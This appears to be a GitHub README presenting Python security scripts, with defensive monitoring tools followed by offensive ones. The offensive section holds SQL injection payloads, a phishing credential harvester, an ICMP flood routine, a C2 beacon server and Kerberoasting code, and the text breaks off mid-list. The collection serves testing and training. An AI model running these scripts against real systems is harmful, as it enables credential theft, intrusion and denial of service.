# 🐍 Python CyberSecurity Scripts — Blue Team & Red Team (30 Scripts)

> **30 ready-to-run Python scripts for SOC analysts, penetration testers, and security engineers.**
> Organized by team role and difficulty — Easy → Intermediate → Advanced.
> Covers log analysis, threat hunting, network forensics, AD auditing, cloud security, C2 simulation, exploitation, and post-exploitation.

<!-- GitHub Topics (add these under your repo Settings → About → Topics) -->
<!-- python · cybersecurity · blue-team · red-team · penetration-testing · soc · dfir · threat-hunting · security-tools · ethical-hacking · infosec · ctf · network-security · malware-analysis · cloud-security -->

> ⭐ **If this helped you, star the repo** — it helps other security professionals find it.

---

<div align="center">

![Python](https://img.shields.io/badge/Python-3.8%2B-3776AB?logo=python&logoColor=white)
![License](https://img.shields.io/badge/License-MIT-22c55e)
![Blue Team](https://img.shields.io/badge/Blue%20Team-15%20Scripts-0078D7)
![Red Team](https://img.shields.io/badge/Red%20Team-15%20Scripts-CC0000)
![Level](https://img.shields.io/badge/Levels-Easy%20%7C%20Intermediate%20%7C%20Advanced-f97316)
![Stars](https://img.shields.io/github/stars/yourusername/cybersec-scripts?style=social)
![Forks](https://img.shields.io/github/forks/yourusername/cybersec-scripts?style=social)
![Last Commit](https://img.shields.io/github/last-commit/yourusername/cybersec-scripts)
![PRs Welcome](https://img.shields.io/badge/PRs-Welcome-brightgreen)

**`python`** · **`cybersecurity`** · **`blue-team`** · **`red-team`** · **`penetration-testing`** · **`soc`** · **`dfir`** · **`threat-hunting`** · **`ethical-hacking`** · **`ctf`**

</div>

---

## 📌 Table of Contents

- [Overview](#overview)
- [🔵 Blue Team — Defensive Scripts](#-blue-team--defensive-scripts)
  - [Easy Level](#-easy-level-blue)
  - [Intermediate Level](#-intermediate-level-blue)
  - [Advanced Level](#-advanced-level-blue)
- [🔴 Red Team — Offensive Scripts](#-red-team--offensive-scripts)
  - [Easy Level](#-easy-level-red)
  - [Intermediate Level](#-intermediate-level-red)
  - [Advanced Level](#-advanced-level-red)
- [Prerequisites](#prerequisites)
- [Disclaimer](#disclaimer)

---

## Overview

This repository is designed for **SOC analysts, penetration testers, red teamers, blue teamers, DFIR engineers, and security researchers** who need production-ready Python scripts to streamline both defensive and offensive security tasks. Every script is categorized by **difficulty level** and **use case** for fast, practical reference.

> 📄 **Related files in this repo:**
> - [`README_MASTER_SETUP.md`](./README_MASTER_SETUP.md) — Installation, folder structure, and `setup.sh` for all 60 scripts
> - [`README_Bash_CyberSecurity.md`](./README_Bash_CyberSecurity.md) — 30 Bash scripts for Blue & Red Team

| Category | Total Scripts | Easy | Intermediate | Advanced |
|----------|:---:|:---:|:---:|:---:|
| 🔵 Blue Team | 15 | 5 | 5 | 5 |
| 🔴 Red Team | 15 | 5 | 5 | 5 |

---

## 🔵 Blue Team — Defensive Scripts

> Blue Team scripts focus on **monitoring, detection, incident response, threat intelligence, and hardening**.

---

### 🟢 Easy Level (Blue)

---

#### 01. Log File Analyzer
**`log_analyzer.py`**

**Purpose:** Parse system/application logs and flag anomalies such as repeated failed logins or unusual access patterns.

**Key Features:**
- Reads `.log` and `.txt` log files
- Detects brute-force patterns (e.g., 5+ failed logins from same IP)
- Outputs a clean summary report

**Core Libraries:** `re`, `collections`, `argparse`

```python
import re
from collections import Counter

def analyze_auth_log(filepath):
    failed_logins = Counter()
    pattern = re.compile(r'Failed password.*from (\d+\.\d+\.\d+\.\d+)')
    with open(filepath) as f:
        for line in f:
            match = pattern.search(line)
            if match:
                failed_logins[match.group(1)] += 1
    return {ip: count for ip, count in failed_logins.items() if count >= 5}

results = analyze_auth_log('/var/log/auth.log')
for ip, count in results.items():
    print(f"[ALERT] {ip} — {count} failed login attempts")
```

**Use Case:** Daily log review, SOC L1 triage

---

#### 02. File Integrity Checker
**`file_integrity.py`**

**Purpose:** Generate and compare SHA-256 hashes of critical system files to detect unauthorized changes.

**Key Features:**
- Baseline hash generation
- Change detection on re-scan
- Alert on new, modified, or deleted files

**Core Libraries:** `hashlib`, `os`, `json`

```python
import hashlib, os, json

def hash_file(path):
    sha256 = hashlib.sha256()
    with open(path, 'rb') as f:
        for chunk in iter(lambda: f.read(4096), b''):
            sha256.update(chunk)
    return sha256.hexdigest()

def generate_baseline(directory):
    baseline = {}
    for root, _, files in os.walk(directory):
        for file in files:
            full_path = os.path.join(root, file)
            baseline[full_path] = hash_file(full_path)
    with open('baseline.json', 'w') as f:
        json.dump(baseline, f, indent=2)
    print(f"[+] Baseline saved: {len(baseline)} files hashed")
```

**Use Case:** HIPAA/PCI-DSS compliance, critical asset monitoring

---

#### 03. Open Port Scanner
**`port_scanner.py`**

**Purpose:** Identify open TCP ports on a target host for asset inventory and exposure assessment.

**Key Features:**
- Configurable port range
- Timeout-based scanning
- Banner grabbing for service identification

**Core Libraries:** `socket`, `threading`, `argparse`

```python
import socket
from concurrent.futures import ThreadPoolExecutor

def scan_port(host, port):
    try:
        with socket.create_connection((host, port), timeout=1) as s:
            banner = s.recv(1024).decode(errors='ignore').strip()
            print(f"[OPEN] Port {port} — {banner[:50]}")
    except:
        pass

def scan_host(host, start=1, end=1024):
    print(f"[*] Scanning {host} ports {start}-{end}")
    with ThreadPoolExecutor(max_workers=100) as ex:
        for port in range(start, end + 1):
            ex.submit(scan_port, host, port)
```

**Use Case:** Internal network audits, exposure management

---

#### 04. Password Strength Validator
**`password_validator.py`**

**Purpose:** Enforce organizational password policies by evaluating strength against configurable rules.

**Key Features:**
- Length, complexity, and entropy checks
- Common password/wordlist comparison
- Scoring system (Weak / Fair / Strong / Very Strong)

**Core Libraries:** `re`, `math`, `string`

```python
import re, math

def password_entropy(password):
    charset = 0
    if re.search(r'[a-z]', password): charset += 26
    if re.search(r'[A-Z]', password): charset += 26
    if re.search(r'\d', password): charset += 10
    if re.search(r'[^a-zA-Z0-9]', password): charset += 32
    return len(password) * math.log2(charset) if charset else 0

def validate_password(password):
    entropy = password_entropy(password)
    if entropy < 40: return "WEAK"
    elif entropy < 60: return "FAIR"
    elif entropy < 80: return "STRONG"
    return "VERY STRONG"
```

**Use Case:** HR onboarding, Active Directory policy enforcement

---

#### 05. Email Header Analyzer
**`email_header_analyzer.py`**

**Purpose:** Parse raw email headers to identify phishing indicators, spoofed senders, and suspicious relay chains.

**Key Features:**
- SPF/DKIM/DMARC pass/fail detection
- Sender IP geolocation lookup
- Reply-To mismatch detection

**Core Libraries:** `email`, `re`, `ipaddress`

```python
import email

def analyze_headers(raw_email):
    msg = email.message_from_string(raw_email)
    print(f"From:       {msg.get('From')}")
    print(f"Reply-To:   {msg.get('Reply-To')}")
    print(f"Return-Path:{msg.get('Return-Path')}")
    received = msg.get_all('Received', [])
    print(f"\n[+] Relay Hops: {len(received)}")
    for i, hop in enumerate(received):
        print(f"  Hop {i+1}: {hop[:80]}...")
```

**Use Case:** Phishing investigation, SOC email triage

---

### 🟡 Intermediate Level (Blue)

---

#### 06. Network Traffic Anomaly Detector
**`traffic_anomaly.py`**

**Purpose:** Capture live network packets and flag unusual traffic patterns (port scans, DDoS, data exfiltration).

**Key Features:**
- Real-time packet capture using Scapy
- Baseline traffic profiling
- Alert on deviation thresholds (e.g., >500 packets/sec from one IP)

**Core Libraries:** `scapy`, `collections`, `time`

```python
from scapy.all import sniff, IP, TCP
from collections import defaultdict
import time

packet_counts = defaultdict(int)
THRESHOLD = 500

def detect_anomaly(packet):
    if IP in packet:
        src = packet[IP].src
        packet_counts[src] += 1
        if packet_counts[src] > THRESHOLD:
            print(f"[ALERT] Possible DoS/Scan from {src} — {packet_counts[src]} pkts")

sniff(prn=detect_anomaly, store=False, timeout=60)
```

**Use Case:** SOC monitoring, IDS supplement, SIEM feed

---

#### 07. Vulnerability Report Parser
**`vuln_parser.py`**

**Purpose:** Parse Nessus/OpenVAS XML reports and generate prioritized CSV summaries for remediation teams.

**Key Features:**
- Reads `.nessus` or `.xml` scan files
- Sorts findings by CVSS score
- Exports to CSV with affected hosts and remediation notes

**Core Libraries:** `xml.etree.ElementTree`, `csv`, `pandas`

```python
import xml.etree.ElementTree as ET
import csv

def parse_nessus(file, output_csv):
    tree = ET.parse(file)
    root = tree.getroot()
    findings = []
    for block in root.iter('ReportHost'):
        host = block.get('name')
        for item in block.iter('ReportItem'):
            findings.append({
                'Host': host,
                'Port': item.get('port'),
                'Plugin': item.get('pluginName'),
                'Severity': item.get('severity'),
                'CVSS': item.findtext('cvss_base_score', '0')
            })
    findings.sort(key=lambda x: float(x['CVSS']), reverse=True)
    with open(output_csv, 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=findings[0].keys())
        writer.writeheader()
        writer.writerows(findings)
```

**Use Case:** Vulnerability Management, MSSP reporting

---

#### 08. Active Directory User Auditor
**`ad_auditor.py`**

**Purpose:** Query Active Directory to identify stale accounts, privileged users, and policy violations.

**Key Features:**
- Detects accounts inactive >90 days
- Lists members of Domain Admins group
- Flags accounts with password-never-expires setting

**Core Libraries:** `ldap3`, `datetime`, `csv`

```python
from ldap3 import Server, Connection, ALL, SUBTREE
from datetime import datetime, timedelta

def audit_ad(server_ip, bind_dn, bind_pw, search_base):
    server = Server(server_ip, get_info=ALL)
    conn = Connection(server, bind_dn, bind_pw, auto_bind=True)
    cutoff = (datetime.utcnow() - timedelta(days=90)).strftime('%Y%m%d%H%M%S.0Z')
    conn.search(search_base,
        f'(&(objectClass=user)(lastLogonTimestamp<={cutoff}))',
        attributes=['sAMAccountName', 'lastLogonTimestamp', 'pwdLastSet'])
    for entry in conn.entries:
        print(f"[STALE] {entry.sAMAccountName}")
```

**Use Case:** IAM audit, quarterly access review, compliance

---

#### 09. Threat Intelligence Feed Aggregator
**`ti_aggregator.py`**

**Purpose:** Pull IOCs (IPs, domains, hashes) from multiple public threat intelligence feeds and deduplicate them into a unified blocklist.

**Key Features:**
- Integrates AlienVault OTX, AbuseIPDB, URLhaus
- Deduplication and confidence scoring
- Exports to firewall-ready format

**Core Libraries:** `requests`, `json`, `datetime`

```python
import requests

FEEDS = {
    'URLhaus': 'https://urlhaus-api.abuse.ch/v1/urls/recent/',
    'AbuseIPDB': 'https://api.abuseipdb.com/api/v2/blacklist'
}

def fetch_urlhaus():
    r = requests.post(FEEDS['URLhaus'], data={'limit': 100}, timeout=10)
    data = r.json()
    return [entry['url'] for entry in data.get('urls', []) if entry['url_status'] == 'online']

def aggregate_iocs():
    all_iocs = set()
    urls = fetch_urlhaus()
    all_iocs.update(urls)
    print(f"[+] Total IOCs collected: {len(all_iocs)}")
    with open('blocklist.txt', 'w') as f:
        f.write('\n'.join(all_iocs))
```

**Use Case:** Threat intelligence operationalization, firewall automation

---

#### 10. SIEM Alert Triage Bot
**`siem_triage.py`**

**Purpose:** Automate Level-1 SOC triage by enriching SIEM alerts with context (GeoIP, WHOIS, reputation scores).

**Key Features:**
- Ingests SIEM alert JSON via API or file
- Enriches IPs with MaxMind GeoLite2
- Scores alerts and assigns priority (P1-P4)

**Core Libraries:** `requests`, `geoip2`, `json`, `datetime`

```python
import geoip2.database
import requests

def enrich_ip(ip, geoip_db='GeoLite2-City.mmdb'):
    result = {'ip': ip}
    with geoip2.database.Reader(geoip_db) as reader:
        try:
            response = reader.city(ip)
            result['country'] = response.country.name
            result['city'] = response.city.name
            result['lat'] = response.location.latitude
            result['lon'] = response.location.longitude
        except:
            result['country'] = 'Unknown'
    return result

def triage_alert(alert):
    src_ip = alert.get('source_ip')
    enriched = enrich_ip(src_ip)
    alert['geo'] = enriched
    alert['priority'] = 'P1' if enriched['country'] in ['RU', 'CN', 'KP', 'IR'] else 'P3'
    return alert
```

**Use Case:** SOC automation, alert fatigue reduction

---

### 🔴 Advanced Level (Blue)

---

#### 11. Memory Forensics Extractor
**`memory_forensics.py`**

**Purpose:** Analyze memory dumps to extract running processes, network connections, and potential malware artifacts using Volatility3.

**Key Features:**
- Process tree extraction
- Network socket enumeration
- Detects process injection (DLL hollowing, code cave)
- Generates forensics report

**Core Libraries:** `subprocess`, `json`, `re`, `volatility3` (CLI wrapper)

```python
import subprocess, json

def run_volatility(dump_path, plugin):
    cmd = ['python3', 'vol.py', '-f', dump_path, '--output=json', plugin]
    result = subprocess.run(cmd, capture_output=True, text=True)
    return json.loads(result.stdout)

def extract_processes(dump_path):
    procs = run_volatility(dump_path, 'windows.pslist.PsList')
    suspicious = []
    legitimate = {'explorer.exe', 'svchost.exe', 'lsass.exe', 'winlogon.exe'}
    for proc in procs.get('rows', []):
        name = proc[1].lower()
        parent_pid = proc[3]
        if name in legitimate and parent_pid not in [0, 4]:
            suspicious.append({'name': name, 'pid': proc[0], 'ppid': parent_pid})
    return suspicious
```

**Use Case:** Incident response, malware reverse engineering, DFIR

---

#### 12. Automated Incident Response Orchestrator
**`ir_orchestrator.py`**

**Purpose:** Full SOAR-style orchestration script that triggers automated response actions when security alerts fire.

**Key Features:**
- Listens for SIEM webhook events
- Isolates compromised hosts via API (CrowdStrike/Carbon Black)
- Sends Slack/Teams notifications
- Creates JIRA incident ticket automatically

**Core Libraries:** `flask`, `requests`, `json`, `logging`

```python
from flask import Flask, request, jsonify
import requests, json

app = Flask(__name__)

SLACK_WEBHOOK = 'https://hooks.slack.com/services/YOUR/WEBHOOK/URL'
CROWDSTRIKE_API = 'https://api.crowdstrike.com'

def isolate_host(device_id, token):
    headers = {'Authorization': f'Bearer {token}', 'Content-Type': 'application/json'}
    payload = {'action_parameters': [{'name': 'network_isolation', 'value': 'true'}]}
    r = requests.post(f'{CROWDSTRIKE_API}/devices/entities/devices-actions/v2',
                      headers=headers, json=payload)
    return r.status_code == 200

@app.route('/alert', methods=['POST'])
def handle_alert():
    alert = request.json
    if alert.get('severity') == 'critical':
        isolate_host(alert['device_id'], alert['token'])
        requests.post(SLACK_WEBHOOK, json={'text': f"🚨 Host isolated: {alert['hostname']}"})
    return jsonify({'status': 'processed'}), 200
```

**Use Case:** SOAR automation, enterprise IR playbooks

---

#### 13. DNS Exfiltration Detector
**`dns_exfil_detector.py`**

**Purpose:** Detect data exfiltration via DNS tunneling by analyzing query patterns, entropy, and query volume.

**Key Features:**
- Real-time DNS packet inspection
- Shannon entropy analysis of subdomains
- Detects long/high-entropy subdomains indicative of tunneling
- Alerts on suspicious domains (dnscat2, iodine, etc.)

**Core Libraries:** `scapy`, `math`, `collections`

```python
from scapy.all import sniff, DNS, DNSQR
import math
from collections import Counter

def shannon_entropy(data):
    if not data:
        return 0
    freq = Counter(data)
    length = len(data)
    return -sum((count/length) * math.log2(count/length) for count in freq.values())

def inspect_dns(packet):
    if packet.haslayer(DNS) and packet.haslayer(DNSQR):
        query = packet[DNSQR].qname.decode().strip('.')
        subdomain = query.split('.')[0]
        entropy = shannon_entropy(subdomain)
        if len(subdomain) > 30 or entropy > 3.5:
            print(f"[ALERT] Possible DNS Exfil: {query} (entropy={entropy:.2f})")

sniff(filter='udp port 53', prn=inspect_dns, store=False)
```

**Use Case:** APT detection, data loss prevention, IDS integration

---

#### 14. Cloud Security Posture Analyzer
**`cloud_posture.py`**

**Purpose:** Audit AWS environment against CIS Benchmarks and detect misconfigurations (public S3, open security groups, MFA gaps).

**Key Features:**
- Checks all S3 buckets for public access
- Lists security groups with 0.0.0.0/0 rules
- Verifies MFA on IAM root account
- Exports findings in SARIF format

**Core Libraries:** `boto3`, `json`, `datetime`

```python
import boto3, json

def audit_s3_public_buckets():
    s3 = boto3.client('s3')
    findings = []
    buckets = s3.list_buckets()['Buckets']
    for bucket in buckets:
        name = bucket['Name']
        try:
            acl = s3.get_bucket_acl(Bucket=name)
            for grant in acl['Grants']:
                grantee = grant.get('Grantee', {})
                if grantee.get('URI') == 'http://acs.amazonaws.com/groups/global/AllUsers':
                    findings.append({'bucket': name, 'issue': 'Publicly accessible'})
        except Exception as e:
            findings.append({'bucket': name, 'issue': str(e)})
    return findings

def audit_security_groups():
    ec2 = boto3.client('ec2')
    risky_sgs = []
    sgs = ec2.describe_security_groups()['SecurityGroups']
    for sg in sgs:
        for rule in sg.get('IpPermissions', []):
            for ip_range in rule.get('IpRanges', []):
                if ip_range.get('CidrIp') == '0.0.0.0/0':
                    risky_sgs.append({'GroupId': sg['GroupId'], 'Port': rule.get('FromPort')})
    return risky_sgs
```

**Use Case:** Cloud compliance, DevSecOps pipeline, CSPM supplement

---

#### 15. Malware Behavior Sandbox
**`malware_sandbox.py`**

**Purpose:** Dynamically analyze suspicious binaries in an isolated environment, capturing API calls, file changes, network activity, and registry modifications.

**Key Features:**
- Process monitoring via `psutil` and `watchdog`
- Network capture during execution
- File system change detection
- Generates JSON behavior report

**Core Libraries:** `subprocess`, `psutil`, `watchdog`, `scapy`, `json`

```python
import subprocess, psutil, json, time
from watchdog.observers import Observer
from watchdog.events import FileSystemEventHandler

class FileChangeHandler(FileSystemEventHandler):
    def __init__(self):
        self.changes = []
    def on_any_event(self, event):
        self.changes.append({'type': event.event_type, 'path': event.src_path})

def analyze_sample(sample_path, timeout=30):
    handler = FileChangeHandler()
    observer = Observer()
    observer.schedule(handler, path='C:\\', recursive=True)
    observer.start()
    proc = subprocess.Popen([sample_path], shell=False)
    time.sleep(timeout)
    net_conns = [str(c) for c in psutil.net_connections()]
    proc.terminate()
    observer.stop()
    report = {
        'sample': sample_path,
        'pid': proc.pid,
        'file_changes': handler.changes,
        'network_connections': net_conns
    }
    with open('behavior_report.json', 'w') as f:
        json.dump(report, f, indent=2)
    return report
```

**Use Case:** Malware analysis, threat hunting, reverse engineering support

---

---

## 🔴 Red Team — Offensive Scripts

> ⚠️ **For authorized penetration testing, CTF challenges, and security research ONLY.**
> Unauthorized use is illegal. Always obtain written permission before testing any system.

---

### 🟢 Easy Level (Red)

---

#### 01. Subdomain Enumerator
**`subdomain_enum.py`**

**Purpose:** Discover subdomains of a target domain using wordlist brute-forcing and DNS resolution.

**Key Features:**
- Threaded DNS resolution for speed
- Wordlist-based enumeration
- Wildcard DNS detection
- Saves live subdomains to file

**Core Libraries:** `dns.resolver`, `threading`, `argparse`

```python
import dns.resolver
from concurrent.futures import ThreadPoolExecutor

def resolve_subdomain(domain, sub):
    target = f"{sub}.{domain}"
    try:
        answers = dns.resolver.resolve(target, 'A')
        ips = [str(r) for r in answers]
        print(f"[FOUND] {target} → {', '.join(ips)}")
        return target
    except:
        return None

def enumerate_subdomains(domain, wordlist='subdomains.txt'):
    with open(wordlist) as f:
        subs = [line.strip() for line in f]
    with ThreadPoolExecutor(max_workers=50) as ex:
        results = list(ex.map(lambda s: resolve_subdomain(domain, s), subs))
    return [r for r in results if r]
```

**Use Case:** Reconnaissance, attack surface discovery

---

#### 02. Banner Grabber
**`banner_grabber.py`**

**Purpose:** Grab service banners from open ports to fingerprint software versions for vulnerability research.

**Key Features:**
- TCP banner grabbing
- HTTP server header extraction
- SSH version identification
- Output to JSON

**Core Libraries:** `socket`, `requests`, `json`

```python
import socket, json

def grab_banner(host, port, timeout=3):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((host, port))
        s.send(b'HEAD / HTTP/1.0\r\n\r\n')
        banner = s.recv(1024).decode(errors='ignore')
        s.close()
        return {'host': host, 'port': port, 'banner': banner.strip()}
    except Exception as e:
        return {'host': host, 'port': port, 'error': str(e)}

def grab_all(host, ports=[21, 22, 23, 25, 80, 443, 8080]):
    results = [grab_banner(host, p) for p in ports]
    print(json.dumps(results, indent=2))
    return results
```

**Use Case:** Recon, asset fingerprinting, CVE mapping

---

#### 03. Directory Brute Forcer
**`dir_bruteforce.py`**

**Purpose:** Discover hidden directories and files on web servers using wordlist-based fuzzing.

**Key Features:**
- Multi-threaded requests
- Custom status code filtering
- File extension fuzzing support
- Progress bar display

**Core Libraries:** `requests`, `threading`, `tqdm`

```python
import requests
from concurrent.futures import ThreadPoolExecutor
from tqdm import tqdm

def check_path(base_url, path):
    url = f"{base_url.rstrip('/')}/{path}"
    try:
        r = requests.get(url, timeout=5, allow_redirects=False)
        if r.status_code in [200, 201, 301, 302, 403]:
            print(f"\n[{r.status_code}] {url}")
            return url
    except:
        pass

def brute_force_dirs(base_url, wordlist='common.txt'):
    with open(wordlist) as f:
        paths = [line.strip() for line in f]
    with ThreadPoolExecutor(max_workers=30) as ex:
        list(tqdm(ex.map(lambda p: check_path(base_url, p), paths), total=len(paths)))
```

**Use Case:** Web app pen testing, CTF, bug bounty

---

#### 04. Default Credential Checker
**`default_creds.py`**

**Purpose:** Test network devices and web services against lists of known default credentials.

**Key Features:**
- HTTP Basic Auth / Form login support
- SSH credential testing via Paramiko
- Configurable delay to avoid lockout
- Reports successful logins

**Core Libraries:** `requests`, `paramiko`, `time`

```python
import requests, time

DEFAULT_CREDS = [
    ('admin', 'admin'), ('admin', 'password'), ('admin', '1234'),
    ('root', 'root'), ('admin', ''), ('user', 'user')
]

def check_http_auth(url, username, password):
    try:
        r = requests.get(url, auth=(username, password), timeout=5)
        if r.status_code == 200:
            print(f"[SUCCESS] {url} — {username}:{password}")
            return True
    except:
        pass
    return False

def test_default_creds(url, cred_list=DEFAULT_CREDS, delay=0.5):
    for user, pwd in cred_list:
        if check_http_auth(url, user, pwd):
            return (user, pwd)
        time.sleep(delay)
    return None
```

**Use Case:** Internal network assessment, IoT security testing

---

#### 05. Google Dorking Automator
**`google_dork.py`**

**Purpose:** Automate OSINT collection using Google advanced search operators to find exposed files, login panels, and sensitive data.

**Key Features:**
- Predefined dork templates (login pages, config files, cameras)
- Pagination support
- Results deduplication
- Export to CSV

**Core Libraries:** `requests`, `bs4`, `urllib`, `time`

```python
import requests, time
from bs4 import BeautifulSoup
from urllib.parse import quote

DORKS = [
    'site:{target} filetype:pdf',
    'site:{target} inurl:login',
    'site:{target} intitle:"index of"',
    'site:{target} ext:env OR ext:cfg OR ext:ini',
]

def google_dork(target, dork_template):
    query = dork_template.format(target=target)
    url = f"https://www.google.com/search?q={quote(query)}&num=20"
    headers = {'User-Agent': 'Mozilla/5.0'}
    r = requests.get(url, headers=headers, timeout=10)
    soup = BeautifulSoup(r.text, 'html.parser')
    return [a['href'] for a in soup.select('a') if 'http' in a.get('href', '')]
```

**Use Case:** OSINT, passive recon, bug bounty discovery

---

### 🟡 Intermediate Level (Red)

---

#### 06. SQL Injection Scanner
**`sqli_scanner.py`**

**Purpose:** Detect SQL injection vulnerabilities in web application parameters using error-based and boolean-based detection.

**Key Features:**
- GET and POST parameter fuzzing
- Error-based detection (MySQL, MSSQL, Oracle)
- Boolean blind injection confirmation
- Safe mode (no data extraction)

**Core Libraries:** `requests`, `bs4`, `itertools`

```python
import requests

PAYLOADS = ["'", "''", "` ", "\"", "1' OR '1'='1", "1; DROP TABLE--", "' OR 1=1--"]
DB_ERRORS = ['sql syntax', 'mysql_fetch', 'ora-01756', 'unterminated string']

def test_sqli(url, param, method='GET'):
    for payload in PAYLOADS:
        data = {param: payload}
        try:
            if method == 'GET':
                r = requests.get(url, params=data, timeout=10)
            else:
                r = requests.post(url, data=data, timeout=10)
            body_lower = r.text.lower()
            if any(err in body_lower for err in DB_ERRORS):
                print(f"[VULN] SQLi detected! Param: {param}, Payload: {payload}")
                return True
        except:
            pass
    return False
```

**Use Case:** Web app pen testing, OWASP Top 10 assessment

---

#### 07. Network Packet Crafter
**`packet_crafter.py`**

**Purpose:** Craft custom TCP/UDP/ICMP packets for network testing, firewall rule validation, and protocol fuzzing.

**Key Features:**
- Custom IP/TCP/UDP header construction
- TCP handshake simulation
- Fragmented packet testing
- Firewall bypass testing (fragmentation, TTL manipulation)

**Core Libraries:** `scapy`, `random`, `argparse`

```python
from scapy.all import IP, TCP, UDP, ICMP, send, sr1, RandShort

def syn_scan(target_ip, port):
    packet = IP(dst=target_ip)/TCP(sport=RandShort(), dport=port, flags='S')
    response = sr1(packet, timeout=2, verbose=0)
    if response and response[TCP].flags == 0x12:
        rst = IP(dst=target_ip)/TCP(sport=packet[TCP].sport, dport=port, flags='R')
        send(rst, verbose=0)
        return 'OPEN'
    return 'CLOSED/FILTERED'

def craft_icmp_flood(target_ip, count=100):
    for _ in range(count):
        packet = IP(dst=target_ip)/ICMP()
        send(packet, verbose=0)
    print(f"[+] Sent {count} ICMP packets to {target_ip}")
```

**Use Case:** Firewall testing, network protocol research, pen testing

---

#### 08. Web Session Hijacker Simulator
**`session_test.py`**

**Purpose:** Test web applications for session fixation, session prediction, and cookie security misconfigurations.

**Key Features:**
- Cookie attribute analysis (Secure, HttpOnly, SameSite)
- Session token entropy testing
- Fixation vulnerability detection
- CSRF token weakness identification

**Core Libraries:** `requests`, `math`, `re`, `collections`

```python
import requests, math
from collections import Counter

def analyze_session_cookie(url):
    r = requests.get(url)
    findings = []
    for cookie in r.cookies:
        if not cookie.secure:
            findings.append(f"[WARN] '{cookie.name}' missing Secure flag")
        if not cookie.has_nonstandard_attr('HttpOnly'):
            findings.append(f"[WARN] '{cookie.name}' missing HttpOnly flag")
        entropy = shannon_entropy(cookie.value)
        if entropy < 3.5:
            findings.append(f"[CRITICAL] '{cookie.name}' has LOW entropy ({entropy:.2f}) — predictable!")
    return findings

def shannon_entropy(value):
    freq = Counter(value)
    length = len(value)
    return -sum((c/length)*math.log2(c/length) for c in freq.values())
```

**Use Case:** OWASP A07 testing, web app assessment, bug bounty

---

#### 09. SMB Share Enumerator
**`smb_enum.py`**

**Purpose:** Enumerate SMB shares, users, and permissions on Windows hosts without authentication or with captured credentials.

**Key Features:**
- Null session enumeration
- Share listing and permission checking
- OS and domain information extraction
- Detects MS17-010 EternalBlue exposure

**Core Libraries:** `impacket`, `socket`, `argparse`

```python
from impacket.smbconnection import SMBConnection

def enumerate_smb(target, username='', password='', domain='WORKGROUP'):
    conn = SMBConnection(target, target, sess_port=445, timeout=10)
    conn.login(username, password, domain)
    shares = conn.listShares()
    results = []
    for share in shares:
        name = share['shi1_netname'][:-1]
        try:
            files = conn.listPath(name, '*')
            results.append({'share': name, 'accessible': True, 'files': len(files)})
            print(f"[OPEN] \\\\{target}\\{name} — {len(files)} items")
        except:
            results.append({'share': name, 'accessible': False})
            print(f"[DENIED] \\\\{target}\\{name}")
    return results
```

**Use Case:** Internal network pen test, lateral movement assessment

---

#### 10. Credential Harvester (Phishing Simulation)
**`cred_harvester.py`**

**Purpose:** Simulate phishing credential capture to test employee awareness and assess organizational defenses.

**Key Features:**
- Clones login page structure
- Captures submitted credentials to log file
- Redirects victim to legitimate site post-capture
- Includes email notification to red team

**Core Libraries:** `flask`, `requests`, `bs4`, `logging`

```python
from flask import Flask, request, redirect, render_template_string
import logging, datetime

app = Flask(__name__)
logging.basicConfig(filename='captured.log', level=logging.INFO)

LOGIN_FORM = '''
<form method="POST" action="/login">
    <input name="username" placeholder="Username" /><br>
    <input name="password" type="password" placeholder="Password" /><br>
    <button type="submit">Login</button>
</form>'''

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        u = request.form.get('username')
        p = request.form.get('password')
        logging.info(f"[{datetime.datetime.now()}] IP={request.remote_addr} U={u} P={p}")
        return redirect('https://legitimate-site.com')
    return render_template_string(LOGIN_FORM)
```

**Use Case:** Phishing simulation, security awareness training

---

### 🔴 Advanced Level (Red)

---

#### 11. Command & Control (C2) Framework (Simplified)
**`c2_framework.py`**

**Purpose:** Demonstrate a basic encrypted C2 channel using HTTP beaconing for authorized red team operations.

**Key Features:**
- AES-encrypted command channels
- HTTP/S beacon disguised as legitimate traffic
- Agent check-in with jitter
- Task queue and result retrieval

**Core Libraries:** `flask`, `requests`, `cryptography`, `uuid`, `time`

```python
from flask import Flask, request, jsonify
from cryptography.fernet import Fernet
import uuid, time, random

app = Flask(__name__)
KEY = Fernet.generate_key()
cipher = Fernet(KEY)
agents = {}
task_queue = {}

@app.route('/beacon/<agent_id>', methods=['GET'])
def beacon(agent_id):
    agents[agent_id] = {'last_seen': time.time(), 'ip': request.remote_addr}
    task = task_queue.pop(agent_id, None)
    if task:
        return jsonify({'task': cipher.encrypt(task.encode()).decode()})
    return jsonify({'task': None}), 204

@app.route('/result/<agent_id>', methods=['POST'])
def result(agent_id):
    encrypted_result = request.json.get('result', '')
    decoded = cipher.decrypt(encrypted_result.encode()).decode()
    print(f"[RESULT from {agent_id}]: {decoded}")
    return jsonify({'status': 'ok'})
```

**Use Case:** Red team C2 simulation, AV/EDR evasion research

---

#### 12. Active Directory Kerberoasting Simulator
**`kerberoast.py`**

**Purpose:** Request Kerberos TGS tickets for service accounts and export hashes for offline cracking — a standard AD attack simulation.

**Key Features:**
- Enumerates SPNs (Service Principal Names) in AD
- Requests TGS tickets for each SPN
- Exports crackable hashes in Hashcat format
- Identifies high-value service accounts

**Core Libraries:** `impacket`, `ldap3`, `argparse`

```python
from impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
from impacket.krb5 import constants
from impacket.krb5.types import Principal, KerberosTime, Ticket
import ldap3

def enumerate_spns(domain, username, password, dc_ip):
    server = ldap3.Server(dc_ip, get_info=ldap3.ALL)
    conn = ldap3.Connection(server, f'{domain}\\{username}', password, auto_bind=True)
    search_filter = '(&(objectClass=user)(servicePrincipalName=*)(!samAccountName=krbtgt))'
    conn.search(f'dc={domain.replace(".", ",dc=")}', search_filter,
                attributes=['sAMAccountName', 'servicePrincipalName'])
    spns = []
    for entry in conn.entries:
        for spn in entry.servicePrincipalName:
            print(f"[SPN] {entry.sAMAccountName} → {spn}")
            spns.append({'user': str(entry.sAMAccountName), 'spn': str(spn)})
    return spns
```

**Use Case:** AD pen testing, privilege escalation path mapping

---

#### 13. Advanced Persistent Threat (APT) Simulation
**`apt_simulation.py`**

**Purpose:** Simulate multi-stage APT attack chains including initial access, persistence, lateral movement, and data staging.

**Key Features:**
- Stage 1: Spear phishing payload delivery simulation
- Stage 2: Persistence via scheduled task/registry
- Stage 3: Internal reconnaissance
- Stage 4: Data staging and simulated exfiltration

